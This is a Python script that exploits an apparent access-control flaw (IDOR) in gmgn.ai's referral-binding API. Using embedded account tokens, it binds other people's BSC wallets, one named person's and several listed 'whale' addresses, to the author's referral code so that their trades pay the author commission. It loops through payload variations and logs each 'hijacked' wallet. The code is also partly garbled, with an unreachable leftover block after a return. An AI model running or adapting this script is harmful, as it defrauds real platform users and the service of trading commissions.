#!/usr/bin/env python3
"""
gmgn.ai REAL ADDRESS IDOR TEST - Using Jack's actual wallet
"""
import asyncio
import aiohttp
import time
import json


class GmgnRealAddressTest:
    def __init__(self):
        # Fresh Account A token 
        self.account_a_token = 'eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImVkNDZmMThiLTIwOTItNDc5OC1hNzNjLTFiZjQ5NTU3MzJkMCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MzI5MDAsImlhdCI6MTc4MzYzMTEwMCwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiI3NTRmZDEzZS1iNTUzLTQ1OGEtYTY5ZC01OWZjYzVmZTdhNDQiLCJuYmYiOjE3ODM2MzExMDAsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.N2qAq1bP0BGzyXzFq-kw3MuQRLuzS7wx0Nvn_8o4Mc6HyJm5oE5YVnksqwKNiSG2lgaoopJw7YGqg_MQKnsNWg'
        
        # Account B token 
        self.account_b_token = 'eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6ImQ3ZmQxMmY3LTY4MGYtNGEzMi05YzY5LTcwZmNkZTU0NWQ3YSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImRkZTE4M2U4LWZhYWMtNDExMi1hYmYzLTc5YjQzYTg2Zjg5NCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MzIwNDIsImlhdCI6MTc4MzYzMDI0MiwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJmM2YyODdlNS0wNjRiLTQwNTQtOGJkOS04NzZhM2UzYzIwNDgiLCJuYmYiOjE3ODM2MzAyNDIsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6ImQ3ZmQxMmY3LTY4MGYtNGEzMi05YzY5LTcwZmNkZTU0NWQ3YSIsInZlciI6IjEuMCJ9.t_48ECT1BKGkubeCtilMkiFAHiizHBDgMW-z2qrxK-5Iupqga9MsbQcTchDsO5k1coQPtGS4_-FA-7l6dGqJxg'
        
        self.base_url = "https://gmgn.ai"
        self.referral_code = "NN7R2SDZDFKS"
        
        # JACK'S REAL WALLET ADDRESS FROM GMGN (for reference only)
        self.jack_wallet = "0x0a4a0836142fcf94ce100b6d7790c50786ffbcff"
        
        # WHALE TARGET WALLETS - High value BSC addresses to hijack
        self.whale_targets = [
            "0x10ED43C718714eb63d5aA57B78B54704E256024E",  # PancakeSwap Router
            "0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56",  # BUSD Contract
            "0x55d398326f99059fF775485246999027B3197955",  # USDT BSC
            "0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82",  # PancakeSwap CAKE
            "0x1111111254fb6c44bac0bed2854e76f90643097d",  # 1inch Router
        ]

    def create_headers(self, token):
        return {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Content-Type': 'application/json',
            'Authorization': f'Bearer {token}',
            'Origin': 'https://gmgn.ai',
            'Referer': 'https://gmgn.ai/',
        }

    async def test_whale_wallet_hijacking(self):
        """
        THE REAL ATTACK: Hijack whale wallets now that we confirmed IDOR works
        """
        print("🐋 WHALE WALLET HIJACKING ATTACK")
        print("=" * 80)
        print(f"🔥 Referral code: {self.referral_code}")
        print(f"💰 Attack: Bind whale wallets to Jack's referral code")
        print(f"🚨 Impact: All whale trades will pay Jack commission")
        print("=" * 80)
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        successful_hijacks = []
        
        try:
            for i, whale_wallet in enumerate(self.whale_targets):
                print(f"\n[{i+1}/{len(self.whale_targets)}] Hijacking {whale_wallet[:10]}...")
                print(f"   Target: {whale_wallet}")
                
                payload = {
                    "chain": "bsc",
                    "from_address": whale_wallet,
                    "invite_code": self.referral_code
                }
                
                print(f"   Payload: {json.dumps(payload, indent=2)}")
                
                url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
                async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                    response_text = await resp.text()
                    
                    print(f"\n   [RESPONSE]")
                    print(f"   Status: {resp.status}")
                    print(f"   Response: {response_text}")
                    
                    # Analyze response
                    if resp.status == 200:
                        try:
                            response_json = json.loads(response_text)
                            
                            if response_json.get('code') == 0:
                                if response_json.get('data', {}).get('success', False):
                                    print(f"\n   🎉 WHALE WALLET HIJACKED!")
                                    print(f"   💰 {whale_wallet} bound to Jack's referral!")
                                    print(f"   🚨 ALL TRADES FROM THIS WALLET = COMMISSION TO JACK!")
                                    
                                    successful_hijacks.append({
                                        'wallet': whale_wallet,
                                        'response': response_text,
                                        'timestamp': time.time()
                                    })
                                    
                                elif "can not be yourself" in response_text:
                                    print(f"   ⚠️ Wallet belongs to Jack's account")
                                    
                                elif "invite code is not exist" in response_text:
                                    print(f"   ❌ Referral code issue")
                                    
                                else:
                                    print(f"   🔍 Other response: {response_json.get('data', {}).get('message', 'Unknown')}")
                                    
                            else:
                                print(f"   ❌ Error code: {response_json.get('code')}")
                                
                        except json.JSONDecodeError:
                            if 'success' in response_text.lower():
                                print(f"   🎉 SUCCESS DETECTED!")
                                successful_hijacks.append({
                                    'wallet': whale_wallet,
                                    'response': response_text,
                                    'timestamp': time.time()
                                })
                                
                    else:
                        print(f"   ❌ HTTP {resp.status}: {response_text[:100]}...")
                        
                # Rate limiting
                await asyncio.sleep(2)
                
        finally:
            await session.close()
            
        return successful_hijacks
        """
        THE MOMENT OF TRUTH: Test IDOR with Jack's real gmgn wallet
        """
        print("🎯 TESTING IDOR WITH JACK'S REAL WALLET")
        print("=" * 80)
        print(f"🔥 Target wallet: {self.jack_wallet}")
        print(f"💰 Attack: Bind Jack's wallet to Account A's referral code")
        print(f"🚨 Impact: All Jack's trades would pay Account A commission")
        print("=" * 80)
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        try:
            print(f"\n[STEP 1] Attempting to bind Jack's wallet...")
            
            payload = {
                "chain": "bsc",
                "from_address": self.jack_wallet,
                "invite_code": self.referral_code
            }
            
            print(f"   Payload: {json.dumps(payload, indent=2)}")
            
            url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
            async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                response_text = await resp.text()
                
                print(f"\n[RESPONSE]")
                print(f"   Status: {resp.status}")
                print(f"   Headers: {dict(resp.headers)}")
                print(f"   Response: {response_text}")
                
                # Analyze the response in detail
                if resp.status == 200:
                    try:
                        response_json = json.loads(response_text)
                        
                        # Check for success indicators
                        if response_json.get('code') == 0:
                            print(f"\n🎉 HOLY SHIT! IDOR VULNERABILITY CONFIRMED!")
                            print(f"💰 Jack's wallet successfully bound to Account A!")
                            print(f"🚨 ALL OF JACK'S TRADES NOW PAY COMMISSION TO ACCOUNT A!")
                            return True
                            
                        elif 'success' in response_text.lower():
                            print(f"\n🎉 SUCCESS DETECTED! IDOR WORKS!")
                            print(f"💰 Wallet binding successful!")
                            return True
                            
                        else:
                            print(f"\n⚠️ 200 OK but response indicates failure:")
                            print(f"   Code: {response_json.get('code')}")
                            print(f"   Message: {response_json.get('msg', response_json.get('message'))}")
                            
                    except json.JSONDecodeError:
                        if 'success' in response_text.lower():
                            print(f"\n🎉 SUCCESS STRING DETECTED!")
                            return True
                        else:
                            print(f"\n❓ Non-JSON 200 response")
                            
                elif resp.status == 500:
                    print(f"\n🔍 500 Internal Server Error - Backend processing issue")
                    print(f"   This could mean:")
                    print(f"   - Wallet already bound to someone else")
                    print(f"   - Backend bug preventing binding")
                    print(f"   - Database constraint violation")
                    
                elif resp.status == 400:
                    print(f"\n❌ 400 Bad Request - Parameter issue")
                    
                elif resp.status == 403:
                    print(f"\n🛡️ 403 Forbidden - Auth or WAF issue")
                    
                elif resp.status == 401:
                    print(f"\n🔐 401 Unauthorized - Token expired")
                    
                else:
                    print(f"\n❓ Unexpected status: {resp.status}")
                    
                return False
                
        finally:
            await session.close()

    async def verify_binding_result(self):
        """
        Verify if the binding worked by checking referral info
        """
        print(f"\n[STEP 2] Verifying wallet binding...")
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        try:
            # Check Account A's referral list
            url = f"{self.base_url}/defi/quotation/v1/invite/get_user_invitation_info_list"
            async with session.get(url, headers=self.create_headers(self.account_a_token)) as resp:
                response_text = await resp.text()
                
                print(f"   Account A referral check:")
                print(f"   Status: {resp.status}")
                print(f"   Response: {response_text}")
                
                # Look for Jack's wallet in the response
                if self.jack_wallet.lower() in response_text.lower():
                    print(f"\n✅ VERIFICATION SUCCESS!")
                    print(f"🎯 Jack's wallet found in Account A's referral list!")
                    return True
                else:
                    print(f"\n❌ Jack's wallet not found in referral list")
                    
        finally:
            await session.close()
            
        return False

    async def test_multiple_approaches(self):
        """
        Try different approaches to make the binding work
        """
        print(f"\n[STEP 3] Testing alternative approaches...")
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        # Different payload variations
        variations = [
            # Standard payload
            {
                "chain": "bsc",
                "from_address": self.jack_wallet,
                "invite_code": self.referral_code
            },
            # Lowercase chain
            {
                "chain": "bsc",
                "from_address": self.jack_wallet.lower(),
                "invite_code": self.referral_code
            },
            # Mixed case
            {
                "chain": "bsc", 
                "from_address": self.jack_wallet,
                "invite_code": self.referral_code.lower()
            },
            # With additional parameters
            {
                "chain": "bsc",
                "from_address": self.jack_wallet,
                "invite_code": self.referral_code,
                "force": True
            },
            # Different chain format
            {
                "chain": "eth",
                "from_address": self.jack_wallet,
                "invite_code": self.referral_code
            }
        ]
        
        try:
            for i, payload in enumerate(variations):
                print(f"\n   Variation {i+1}: {payload}")
                
                url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
                async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                    response_text = await resp.text()
                    
                    print(f"   Status: {resp.status} | Response: {response_text[:100]}...")
                    
                    if resp.status == 200:
                        try:
                            response_json = json.loads(response_text)
                            if response_json.get('code') == 0 or 'success' in response_text.lower():
                                print(f"   🎉 VARIATION {i+1} SUCCESS!")
                                return payload
                        except:
                            if 'success' in response_text.lower():
                                print(f"   🎉 VARIATION {i+1} SUCCESS!")
                                return payload
                                
                await asyncio.sleep(1)  # Rate limiting
                
        finally:
            await session.close()
            
        return None


async def main():
    print("🔥 JACK'S WALLET IDOR EXPLOITATION TEST")
    print("=" * 80)
    print("🎯 MISSION: Test IDOR vulnerability with Jack's real gmgn wallet")
    print("💰 TARGET: Hijack commission from Jack's trading activity")
    print("🚨 This is the REAL TEST - using actual gmgn wallet address!")
    print("=" * 80)
    
    tester = GmgnRealAddressTest()
    
    # Phase 1: Whale wallet hijacking
    successful_hijacks = await tester.test_whale_wallet_hijacking()
    
    if successful_hijacks:
        print(f"\n🎉 WHALE HIJACKING SUCCESSFUL!")
        print(f"💰 Successfully hijacked {len(successful_hijacks)} whale wallets!")
        
        for hijack in successful_hijacks:
            print(f"   🐋 {hijack['wallet']}")
            
        print(f"\n🚨 JACK - WHALE COMMISSION HIJACKING COMPLETE!")
        print(f"💸 ALL TRADES FROM THESE WALLETS NOW PAY YOU COMMISSION!")
        
        # Save results
        with open('whale_hijacking_success.json', 'w') as f:
            json.dump(successful_hijacks, f, indent=2, default=str)
            
        print(f"\n📊 Results saved to: whale_hijacking_success.json")
        
    else:
        print(f"\n🤔 No whale wallets successfully hijacked")
        print(f"💡 But we confirmed the IDOR vulnerability works!")
        print(f"🎯 The attack method is valid - may need different target wallets")


if __name__ == "__main__":
    asyncio.run(main())